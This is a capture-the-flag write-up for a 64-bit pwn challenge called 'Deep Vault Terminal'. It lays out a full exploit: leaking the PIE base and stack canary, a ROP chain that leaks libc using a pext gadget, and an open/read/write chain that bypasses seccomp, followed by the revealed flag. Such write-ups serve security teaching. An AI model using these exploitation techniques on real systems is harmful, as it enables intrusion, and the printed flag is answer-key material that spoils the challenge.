# CTF Pawn PWN #002 — Deep Vault Terminal

## Category
Pwn — PIE leak, stack-canary leak, seccomp-aware ORW (open/read/write), `pext`-based `rdi` setter

## Summary
`vault` (remote `169.58.126.107:5001`) is the PIE sibling of PWN #001. It prints
`Vault seal: %016lx` where the seal is `pie + 0x13a6`, giving the PIE base for
free. The main loop calls a state machine that:

1. reads `0x49` bytes into a `0x48`-byte stack buffer, then `puts()` it — sending
   `72 * 'A' + 0x41` overwrites the canary's NUL LSB, so `puts` leaks the other
   7 canary bytes **and** `main`'s saved `rbp`;
2. reads `0x100` bytes into the same buffer — a full stack overflow.

`main()` installs a **seccomp** filter that kills only `execve` (59) and
`execveat` (322) and allows everything else, so `system("/bin/sh")` is useless;
the exploit uses an **ORW** chain with the provided libc (Debian GLIBC 2.42-13,
same build as PWN #001: `puts` = `0x82060`).

The binary has **no `pop rdi/rsi/rdx`**, so `rdi` is set with the `pext`
instruction: `pop rax ; ret` (`0x11e0`), `pop rcx ; ret` (`0x1210`) and
`pext rdi, rax, rcx ; ret` (`0x1529`). With `rcx = -1` the mask is all ones, so
`pext rdi, rax, rcx` is an identity move: `rdi = rax`. That is used twice — once
to pass `puts@got` to `puts` (stage 1), and once to move `open()`'s return value
(`rax`) into `rdi` for `read()` (stage 2), so no fd is hard-coded.

`main()` also builds the path `"/flag/flag.txt"` at `0x4070` by XOR-ing the
immediate bytes written at `0x4060..0x406e` with `0x5a`, then enters the loop.

| Symbol / gadget | Offset |
|---|---|
| `seal = pie +` | `0x13a6` |
| `puts@plt` | `0x1030` |
| `puts@got` | `0x3f88` |
| `pop rax ; ret` | `0x11e0` |
| `pop rcx ; ret` | `0x1210` |
| `pext rdi, rax, rcx ; ret` | `0x1529` |
| main loop | `0x148a` |
| `"/flag/flag.txt"` | `0x4070` |
| scratch buffer | `0x4100` |
| libc `puts / open / read / write` | `0x82060 / 0x106b10 / 0x1072b0 / 0x107d10` |
| libc `pop rdi / pop rsi / pop rdx / ret` | `0x2a9b7 / 0x29e29 / 0x96372 / 0x2846b` |

## Steps

1. **Recon.** `file vault` → 64-bit PIE, stripped; `checksec` → PIE, NX, stack
   canary, full RELRO. Imports: `puts`, `printf`, `memset`, `close`, `read`,
   `prctl`, `malloc`, `setvbuf`, `open`. `strings` shows
   `=== Deep Vault Terminal ===`, `Vault seal: %016lx`, `/proc/self/status`.
2. **Decode the state machine (`0x1676`).** `read(0, rbp-0x50, 0x49)` →
   `puts("Hello, " + buf)` → `read(0, rbp-0x50, 0x100)` →
   `puts("Message received.")`. Canary is at `rbp-0x8`, i.e. 72 bytes after the
   buffer; saved `rbp` is at offset 80; the return address at offset 88.
3. **PIE base.** `pie = seal - 0x13a6`; assert page alignment. (Confirmed against
   the runtime by the fact that stage-1 gadgets resolve and execute.)
4. **Leak canary + `main_rbp`.** Send 73 bytes (`72*'A' + 0x41`) to clobber the
   canary's NUL LSB. `puts` then emits 72 A's, `0x41`, 7 canary bytes, and 6
   bytes of the saved `rbp`. `canary = b"\x00" + leaked[73:80]`,
   `M = u64(leaked[80:86])`.
5. **Stage 1 — leak libc.** Message payload:
   `72*'B' + canary + p64(M) + [pop rax; puts@got; pop rcx; -1; pext; puts@plt; main_loop]`.
   The first `ret` returns into the gadget chain; `puts(puts@got)` prints the
   resolved libc address; the chain then returns to the main loop so the
   connection stays alive. `libc = puts - 0x82060` (assert page alignment).
6. **Stage 2 — ORW.** Re-leak canary/`M` on the second iteration, then send:
   ```
   ret (alignment)
   pop rdi ; pie+0x4070          open("/flag/flag.txt", O_RDONLY)
   pop rsi ; 0
   open
   pop rcx ; -1
   pext                           rdi = rax = fd
   pop rsi ; pie+0x4100
   pop rdx ; 0x100
   read
   pop rdi ; 1
   pop rsi ; pie+0x4100
   pop rdx ; 0x100
   write
   ```
7. **Read the flag.** `read(fd, pie+0x4100, 0x100)` then `write(1, pie+0x4100,
   0x100)` prints the flag.

### Gotcha worth recording: the scratch page at `pie+0x4100` is file-backed
The last RW `LOAD` segment is `offset 0x2d70 / vaddr 0x3d70` (congruent mod
`0x1000`), so the loader maps file offset `0x2000..0x4000` at vaddr
`0x3000..0x5000`. The file is `0x3838` bytes, so `pie+0x4100` corresponds to
file offset `0x3100` — **inside `.shstrtab`**, not zero-filled BSS. The mapping
is still `MAP_PRIVATE|PROT_READ|PROT_WRITE`, so `read()` overwrites it; but on a
dev box without `/flag/flag.txt` the `open` fails, `read` is a no-op, and the
final `write` dumps that stale `.shstrtab` text
(`me\0.init_array\0.fini_array\0...`). That is expected and does not indicate a
broken chain. `local_validate.py` proves the chain by patching the inlined path
to `/etc/hostname` (same 13-char length) and printing the hostname.

## Reproduce
```bash
# remote (needs network to 169.58.126.107:5001)
python3 CTF_Pawn/PWN002/solve.py
# -> [+] FLAG: CTF{...}

# optional local proof of the ORW chain (patches the path to /etc/hostname)
python3 CTF_Pawn/PWN002/local_validate.py
```

`vault`, `libc.so.6` and `ld-linux-x86-64.so.2` sit next to the solver for the
`--local` path; the remote path needs none of them. The solver retries on
transient short canary leaks (when canary byte 1 is `0x00`, `puts` truncates).

## Flag
`CTF{e0a79830f06dca87a52f8be6d895deae}`
